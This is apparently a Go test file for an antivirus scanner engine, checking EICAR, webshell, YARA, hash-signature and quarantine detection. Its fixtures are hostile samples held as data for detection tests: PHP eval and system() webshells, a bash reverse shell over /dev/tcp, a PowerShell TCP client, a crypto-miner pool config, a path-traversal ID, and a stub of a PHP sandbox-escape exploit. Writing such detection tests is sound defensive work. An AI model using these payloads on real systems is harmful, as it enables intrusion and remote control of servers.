// QuanticoBit.com — feito por Rodolfo Brandão (RodolfoBrandaoOficial) · disponibilizado gratuitamente

package core

import (
	"archive/zip"
	"bytes"
	"crypto/md5"
	"crypto/sha256"
	"encoding/hex"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

func testEngine(t *testing.T) *Engine {
	t.Helper()
	t.Setenv("QBSHIELD_HOME", t.TempDir())
	cfg := DefaultConfig()
	e, err := NewEngine(cfg)
	if err != nil {
		t.Fatal(err)
	}
	return e
}

func eicar() []byte {
	return []byte(strings.Join([]string{"X5O!P%@AP[4\\PZX54(P^)7CC)7}$", "EICAR-STANDARD-", "ANTIVIRUS-TEST-FILE!", "$H+H*"}, ""))
}

func write(t *testing.T, dir, name string, b []byte) string {
	t.Helper()
	p := filepath.Join(dir, name)
	_ = os.MkdirAll(filepath.Dir(p), 0o755)
	if err := os.WriteFile(p, b, 0o644); err != nil {
		t.Fatal(err)
	}
	return p
}

func TestBuiltinRulesLoad(t *testing.T) {
	e := testEngine(t)
	s := e.DB().Stats
	if s.YaraRules < 20 || s.YaraUnsupported != 0 {
		t.Fatalf("regras embutidas: %d ok, %d não suportadas", s.YaraRules, s.YaraUnsupported)
	}
}

func TestEicarAndClean(t *testing.T) {
	e := testEngine(t)
	d := t.TempDir()
	dets, _, err := e.ScanFile(write(t, d, "eicar.com", eicar()))
	if err != nil || len(dets) != 1 || dets[0].Name != "Eicar-Test-Signature" {
		t.Fatalf("eicar: %v %v", dets, err)
	}
	dets, _, _ = e.ScanFile(write(t, d, "ok.txt", []byte("olá mundo, arquivo normal\n")))
	if len(dets) != 0 {
		t.Fatalf("falso positivo: %v", dets)
	}
}

func TestWebshellRules(t *testing.T) {
	e := testEngine(t)
	d := t.TempDir()
	cases := map[string]string{
		"a.php":  `<?php @eval(base64_decode($_POST['x'])); ?>`,
		"b.php":  `<?php system($_GET['c']); ?>`,
		"c.php":  strings.Repeat("goto Ab1; Ab1: ", 10) + "<?php ",
		"d.json": `[{"Name":"<?php echo 1;","Value":"x"}]`,
		"e.sh":   "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1",
		"f.conf": "url = stratum+tcp://pool.minexmr.com:4444\n# xmrig config",
		"g.ps1":  `$c = New-Object System.Net.Sockets.TCPClient("1.2.3.4",80);$s = $c.GetStream()`,
	}
	for n, c := range cases {
		dets, _, err := e.ScanFile(write(t, d, n, []byte(c)))
		if err != nil || len(dets) == 0 {
			t.Errorf("%s não detectado (%v)", n, err)
		}
	}
	for _, n := range []string{"ok1.php", "ok2.sh"} {
		c := map[string]string{"ok1.php": `<?php echo "olá"; function soma($a,$b){return $a+$b;}`, "ok2.sh": "#!/bin/sh\necho oi\nls -la\n"}[n]
		if dets, _, _ := e.ScanFile(write(t, d, n, []byte(c))); len(dets) != 0 {
			t.Errorf("falso positivo em %s: %v", n, dets)
		}
	}
}

func TestHeuristicNames(t *testing.T) {
	e := testEngine(t)
	d := t.TempDir()
	dets, _, _ := e.ScanFile(write(t, d, "uploads/foto.jpg", []byte("<?php echo 1; ?>")))
	if len(dets) == 0 {
		t.Fatal("PHP escondido em .jpg não detectado")
	}
	dets, _, _ = e.ScanFile(write(t, d, "x/yuca_ab12.php", []byte("<?php // nada ?>")))
	if len(dets) == 0 {
		t.Fatal("nome yuca_ não detectado")
	}
}

func TestZipArchive(t *testing.T) {
	e := testEngine(t)
	d := t.TempDir()
	var b bytes.Buffer
	zw := zip.NewWriter(&b)
	w, _ := zw.Create("dentro/eicar.com")
	w.Write(eicar())
	zw.Close()
	dets, _, _ := e.ScanFile(write(t, d, "a.zip", b.Bytes()))
	if len(dets) == 0 || !strings.Contains(dets[0].Path, "!dentro/eicar.com") {
		t.Fatalf("zip: %v", dets)
	}
}

func TestHashAndBodySigs(t *testing.T) {
	e := testEngine(t)
	home := Home()
	content := []byte("conteudo-malicioso-de-teste-123456")
	m := md5.Sum(content)
	s := sha256.Sum256(content)
	sd := Dir("sigs")
	os.WriteFile(filepath.Join(sd, "t.hdb"), []byte(fmt.Sprintf("%s:%d:Test.MD5\n", hex.EncodeToString(m[:]), len(content))), 0o600)
	body := []byte("AAAA--cabecalho--XYZW0123456789--fim")
	os.WriteFile(filepath.Join(sd, "t.ndb"), []byte("Test.Body:0:*:41414141{1}2d63616265{3-9}58595a57\nTest.Wild:0:*:41414141??2d\n"), 0o600)
	os.WriteFile(filepath.Join(sd, "t.hsb"), []byte(hex.EncodeToString(s[:])+":*:Test.SHA\n"), 0o600)
	os.WriteFile(filepath.Join(sd, "t.fp"), []byte("00000000000000000000000000000000:1:FP\n"), 0o600)
	os.WriteFile(filepath.Join(sd, "t.ips"), []byte("# x\n198.51.100.0/24 ; SBL1\n8.8.4.4\n"), 0o600)
	if err := e.Reload(); err != nil {
		t.Fatal(err)
	}
	_ = home
	d := t.TempDir()
	if dets, _, _ := e.ScanFile(write(t, d, "h.bin", content)); len(dets) == 0 || !strings.HasPrefix(dets[0].Name, "Test.") {
		t.Fatalf("hash: %v", dets)
	}
	dets, _, _ := e.ScanFile(write(t, d, "b.bin", body))
	found := false
	for _, x := range dets {
		if x.Name == "Test.Body" {
			found = true
		}
	}
	if !found {
		t.Fatalf("assinatura de corpo com lacunas não detectada: %v", dets)
	}
	if _, ok := e.DB().BadIP(parseIP("198.51.100.77")); !ok {
		t.Fatal("CIDR não casou")
	}
	if _, ok := e.DB().BadIP(parseIP("8.8.4.4")); !ok {
		t.Fatal("IP não casou")
	}
}

func TestYaraConditions(t *testing.T) {
	src := `
import "pe"
rule A { strings: $a = "foo" $b = { 41 ?? 43 } $c = "bar" nocase wide
  condition: 2 of them and filesize < 1KB and uint16(0) == 0x6f66 }
rule B { strings: $a = "x" condition: pe.is_dll() }
rule C { strings: $a = "zzz" condition: for any i in (1..2) : ( $a at i ) }
rule D { strings: $a = "hello" fullword condition: #a == 2 and not $a at 0 }
`
	rules, un := ParseYara(src, "t")
	if len(rules) != 2 || un != 2 {
		t.Fatalf("parse: %d ok, %d ignoradas", len(rules), un)
	}
	in := []byte("foo.A.C xx B\x00A\x00R")
	_ = in
	if !rules[0].Match([]byte("foo A?C B\x00A\x00R\x00"), 20) {
		// "foo" + hex "41 ?? 43" ("A?C") => 2 of them (a,b); c é wide
		t.Fatal("regra A deveria casar")
	}
	if rules[0].Match([]byte("fxx A?C"), 7) {
		t.Fatal("regra A não deveria casar")
	}
	if !rules[1].Match([]byte("say hello and hello again"), 25) {
		t.Fatal("regra D deveria casar")
	}
}

func TestQuarantineRoundTrip(t *testing.T) {
	e := testEngine(t)
	d := t.TempDir()
	p := write(t, d, "e.com", eicar())
	dets, _, _ := e.ScanFile(p)
	q := NewQuarantine()
	it, err := q.Add(dets[0])
	if err != nil {
		t.Fatal(err)
	}
	if _, err := os.Stat(p); err == nil {
		t.Fatal("original deveria ter sido removido")
	}
	if len(q.List()) != 1 {
		t.Fatal("lista")
	}
	// adulteração é detectada
	qp := filepath.Join(Home(), "quarantine", it.ID+".qb")
	raw, _ := os.ReadFile(qp)
	raw[len(raw)-1] ^= 1
	os.WriteFile(qp, raw, 0o600)
	if _, err := q.Restore(it.ID, "", false); err == nil {
		t.Fatal("restauração de item adulterado deveria falhar")
	}
	raw[len(raw)-1] ^= 1
	os.WriteFile(qp, raw, 0o600)
	dst, err := q.Restore(it.ID, "", false)
	if err != nil || dst != p {
		t.Fatalf("restore: %v %s", err, dst)
	}
	if _, err := q.Restore("../../etc/passwd", "", false); err == nil {
		t.Fatal("id malicioso aceito")
	}
}

func TestConfigRejectsNonLoopback(t *testing.T) {
	c := DefaultConfig()
	c.WebAddr = "0.0.0.0:8765"
	if err := c.Validate(); err == nil || c.WebAddr != "127.0.0.1:8765" {
		t.Fatal("web_addr não-loopback deveria ser corrigido")
	}
}

func TestScanJob(t *testing.T) {
	e := testEngine(t)
	d := t.TempDir()
	write(t, d, "a/eicar.com", eicar())
	write(t, d, "b/ok.txt", []byte("tudo bem"))
	j := e.StartScan(t.Context(), "custom", []string{d}, nil)
	<-j.Done
	s := j.Snapshot()
	if s.State != "done" || s.Files != 2 || len(s.Threats) != 1 {
		t.Fatalf("job: %+v", s)
	}
}

// Caso real: exploit "TimeAfterFree" encontrado em public/storage/index.php de um site comprometido.
func TestPHPSandboxEscapeExploit(t *testing.T) {
	e := testEngine(t)
	d := t.TempDir()
	st := filepath.Join(d, "public", "storage")
	_ = os.MkdirAll(st, 0o755)
	exploit := "<?php\n/**\n * TimeAfterFree — PHP 8 Sandbox Escape (Parameterized Version)\n * PHP 8.2.x - 8.5.x disable_functions bypass\n *\n * Usage: ?cmd=id  or  POST cmd=id\n */\n\n$cmd = $_GET['cmd'] ?? $_POST['cmd'] ?? 'uname -a';\n\nfunction ptr2str($addr, $n = 8) { return ''; }\nclass Pwn { private const zend_string_header = 0x18; private const zif_handler_offset = 0x80; }\n"
	dets, _, _ := e.ScanFile(write(t, st, "index.php", []byte(exploit)))
	if len(dets) == 0 || dets[0].Severity != SevMalware {
		t.Fatalf("exploit não detectado como malware: %+v", dets)
	}
	// variante sem o título, só pelas estruturas internas
	v := "<?php\n$cmd=$_GET['cmd'];function ptr2str($a){}\nclass P{const zend_string_header=0x18; const zif_handler_offset=0x80;}\n"
	if dets, _, _ := e.ScanFile(write(t, st, "v.php", []byte(v))); len(dets) == 0 {
		t.Error("variante não detectada")
	}
	// index.php legítimo do Laravel em public/ não pode disparar
	ok := "<?php\nuse Illuminate\\Http\\Request;\ndefine('LARAVEL_START', microtime(true));\nrequire __DIR__.'/../vendor/autoload.php';\n$app = require_once __DIR__.'/../bootstrap/app.php';\n$app->handleRequest(Request::capture());\n"
	pub := filepath.Join(d, "site", "public")
	_ = os.MkdirAll(pub, 0o755)
	if dets, _, _ := e.ScanFile(write(t, pub, "index.php", []byte(ok))); len(dets) != 0 {
		t.Errorf("falso positivo no index.php do Laravel: %+v", dets)
	}
}

// Regressão: bytes inválidos em UTF-8 mudavam o tamanho no ToLower e estouravam o índice (panic no macOS).
func TestYaraNocaseInvalidUTF8(t *testing.T) {
	rs, _ := ParseYara(`rule R { strings: $a = "needle" nocase fullword condition: $a }`, "t")
	if len(rs) == 0 {
		t.Fatal("parse")
	}
	buf := append(bytes.Repeat([]byte{0xff, 0xfe, 0x80}, 5000), []byte(" NEEDLE ")...)
	if !rs[0].Match(buf, int64(len(buf))) {
		t.Fatal("deveria casar")
	}
}
